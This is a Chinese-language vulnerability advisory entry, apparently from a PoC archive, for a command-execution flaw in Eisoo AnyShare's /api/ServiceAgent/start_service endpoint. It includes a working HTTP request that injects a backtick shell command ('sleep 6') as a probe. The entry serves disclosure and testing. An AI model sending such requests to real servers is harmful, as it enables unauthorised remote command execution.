---
title: 爱数Anyshare智能内容管理平台 /api/ServiceAgent/start_service 命令执行漏洞
cve: ''
severity: 严重
type: HW-2025,命令执行,AI
vendor: ''
product: 爱数Anyshare
published: '2025-07-02'
poc: Public
language: http
source: https://gobysec.net/updates#EISOO
biupoc_url: https://poc.biu.life/ti/ATQaP6gAwoOvZmxEh1is6tiEyDuoEdOlrBE3lGueCdQJ3Suxx11oWISK-6_FL_q98Jc2ALSh-JjS30EuJ7ZNOyPAHqHe2itrUELeO0ANFiFiSerDpMp5L2jRo5gs1S1f_gu9qGJ8x6onnrdCL5bRAHA
references:
- https://stack.chaitin.com/vuldb/detail/b4640952-9be9-4bfa-9d7f-a0be72b35e18
- https://avd.aliyun.com/detail?id=AVD-2025-34160
- https://cn-sec.com/archives/4320091.html
- https://cve.imfht.com/detail/CVE-2025-34160
- https://rivers.chaitin.cn/vuldb/b4640952-9be9-4bfa-9d7f-a0be72b35e18
- https://cn-sec.com/archives/4238198.html
- https://nosec.org/m/share/5887.html
- https://nvd.nist.gov/vuln/detail/CVE-2025-34160
- https://www.sentinelone.com/vulnerability-database/cve-2025-34160/
- https://github.com/advisories/GHSA-77mc-w6j6-jgvg
---

# 爱数Anyshare智能内容管理平台 /api/ServiceAgent/start_service 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ATQaP6gAwoOvZmxEh1is6tiEyDuoEdOlrBE3lGueCdQJ3Suxx11oWISK-6_FL_q98Jc2ALSh-JjS30EuJ7ZNOyPAHqHe2itrUELeO0ANFiFiSerDpMp5L2jRo5gs1S1f_gu9qGJ8x6onnrdCL5bRAHA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：HW-2025,命令执行,AI
- **影响产品**：爱数Anyshare
- **收录日期**：2025-07-02
- **PoC 状态**：Public

## 描述

AnyShare智能内容管理平台是一款软硬件一体化产品，主要面向企业级用户，提供非结构化数据管理方案。爱数Anyshare智能内容管理平台的/api/ServiceAgent/start_service接口存在命令执行漏洞。攻击者可以通过构造特定的请求，在目标服务器上执行任意命令，可能导致服务器被完全控制。

## PoC

```http
POST /api/ServiceAgent/start_service HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate, br
Accept-Language: zh
Connection: keep-alive
Content-Length: 13
Content-Type: text/plain;charset=UTF-8
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

["`sleep 6`"]
```

独立文件：[`pocs/2025/2025_爱数anyshare智能内容管理平台-api-serviceagent-start-service-命令执行漏洞.http`](../../pocs/2025/2025_爱数anyshare智能内容管理平台-api-serviceagent-start-service-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#EISOO
- https://stack.chaitin.com/vuldb/detail/b4640952-9be9-4bfa-9d7f-a0be72b35e18
- https://avd.aliyun.com/detail?id=AVD-2025-34160
- https://cn-sec.com/archives/4320091.html
- https://cve.imfht.com/detail/CVE-2025-34160
- https://rivers.chaitin.cn/vuldb/b4640952-9be9-4bfa-9d7f-a0be72b35e18
- https://cn-sec.com/archives/4238198.html
- https://nosec.org/m/share/5887.html
- https://nvd.nist.gov/vuln/detail/CVE-2025-34160
- https://www.sentinelone.com/vulnerability-database/cve-2025-34160/
- https://github.com/advisories/GHSA-77mc-w6j6-jgvg
